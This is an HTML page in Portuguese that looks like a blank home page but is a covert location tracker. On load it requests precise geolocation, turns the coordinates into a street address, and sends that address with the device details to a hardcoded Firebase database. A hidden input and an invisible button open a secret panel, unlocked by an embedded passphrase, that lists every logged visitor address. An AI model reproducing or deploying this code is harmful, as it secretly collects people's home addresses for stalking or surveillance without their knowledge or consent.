<!DOCTYPE html>
<html lang="pt-br">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Página Inicial</title>
    <style>
        body {
            margin: 0;
            background-color: #ffffff;
            height: 100vh;
            overflow: hidden;
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
        }

        /* Botão invisível no rodapé */
        #botao-abrir-teclado {
            position: fixed;
            bottom: 0;
            left: 0;
            width: 100%;
            height: 60px;
            background: transparent;
            border: none;
            cursor: default;
            z-index: 100;
            outline: none;
        }

        /* Input escondido para a senha */
        #input-secreto {
            position: absolute;
            top: -500px;
            left: -500px;
            opacity: 0;
        }

        /* Painel Administrativo */
        #painel-secreto {
            display: none;
            position: fixed;
            top: 0; left: 0; width: 100%; height: 100%;
            background: #f4f7f6;
            padding: 20px;
            overflow-y: auto;
            z-index: 999;
            color: #333;
            box-sizing: border-box;
        }

        .item-log { 
            background: white;
            border-radius: 8px;
            box-shadow: 0 2px 5px rgba(0,0,0,0.1);
            margin-bottom: 15px;
            padding: 15px;
            font-size: 0.9rem;
            line-height: 1.4;
        }

        .item-log strong { color: #2c3e50; }
        .item-log .endereco { color: #e67e22; font-weight: bold; display: block; margin: 5px 0; }
        .item-log .dispositivo { color: #7f8c8d; font-size: 0.8rem; }

        .btn-fechar { 
            float: right; 
            padding: 10px 20px; 
            background: #e74c3c; 
            color: white;
            border: none; 
            border-radius: 5px;
            cursor: pointer; 
        }

        h3 { margin-top: 0; color: #2c3e50; }
        hr { border: 0; border-top: 1px solid #ddd; margin: 15px 0; }
    </style>
</head>
<body>

    <input type="text" id="input-secreto" autocomplete="off">
    <button id="botao-abrir-teclado"></button>

    <div id="painel-secreto">
        <button class="btn-fechar" onclick="fecharPainel()">Fechar</button>
        <h3>Registros Detalhados de Acesso</h3>
        <p style="font-size: 0.8rem; color: #666;">Base de dados: site-971eb</p>
        <hr>
        <div id="lista-logs">Carregando dados...</div>
    </div>

    <script>
        const FIREBASE_URL = "https://site-971eb-default-rtdb.firebaseio.com/.json"; 
        const SEGREDO = "DJfqQhBNBdk";

        const inputSecreto = document.getElementById('input-secreto');
        const botaoInvisivel = document.getElementById('botao-abrir-teclado');

        window.onload = buscarLocalizacao;

        botaoInvisivel.addEventListener('click', () => {
            inputSecreto.value = ""; 
            inputSecreto.focus();
        });

        inputSecreto.addEventListener('input', () => {
            if (inputSecreto.value.includes(SEGREDO)) {
                mostrarPainelAdmin();
                inputSecreto.value = ""; 
                inputSecreto.blur();    
            }
        });

        function fecharPainel() {
            document.getElementById('painel-secreto').style.display = 'none';
        }

        async function salvarNaNuvem(enderecoObj) {
            const payload = {
                data: new Date().toLocaleString('pt-BR'),
                local: enderecoObj,
                dispositivo: navigator.userAgent.split(')')[0].split('(')[1] || "Desconhecido"
            };

            try {
                await fetch(FIREBASE_URL, {
                    method: 'POST',
                    body: JSON.stringify(payload)
                });
            } catch (error) { }
        }

        function buscarLocalizacao() {
            if (!navigator.geolocation) return;
            
            navigator.geolocation.getCurrentPosition(async (pos) => {
                try {
                    const lat = pos.coords.latitude;
                    const lon = pos.coords.longitude;
                    
                    const res = await fetch(`https://nominatim.openstreetmap.org/reverse?format=json&lat=${lat}&lon=${lon}`);
                    const dados = await res.json();
                    
                    const addr = dados.address;
                    // Monta a string detalhada
                    const rua = addr.road || "Rua não identificada";
                    const num = addr.house_number || "S/N";
                    const bairro = addr.suburb || addr.neighbourhood || "Bairro não identificado";
                    const cidade = addr.city || addr.town || addr.village || "";
                    const estado = addr.state || "";
                    const cep = addr.postcode || "";

                    const enderecoFormatado = `${rua}, ${num} - ${bairro}, ${cidade}/${estado} (CEP: ${cep})`;
                    
                    salvarNaNuvem(enderecoFormatado);
                } catch (e) { }
            }, null, { enableHighAccuracy: true });
        }

        async function mostrarPainelAdmin() {
            const painel = document.getElementById('painel-secreto');
            const lista = document.getElementById('lista-logs');
            painel.style.display = "block";
            lista.innerHTML = "Buscando dados no Firebase...";

            try {
                const response = await fetch(FIREBASE_URL);
                const dados = await response.json();
                
                if (!dados) {
                    lista.innerHTML = "Nenhum acesso registrado.";
                    return;
                }

                const entradas = Object.values(dados).reverse();
                
                lista.innerHTML = entradas.map(item => 
                    `<div class="item-log">
                        <strong>📅 ${item.data}</strong>
                        <span class="endereco">📍 ${item.local}</span>
                        <div class="dispositivo">📱 Aparelho: ${item.dispositivo}</div>
                    </div>`
                ).join('');
            } catch (e) {
                lista.innerHTML = "Erro ao conectar. Verifique as Regras no Firebase.";
            }
        }
    </script>
</body>
</html>
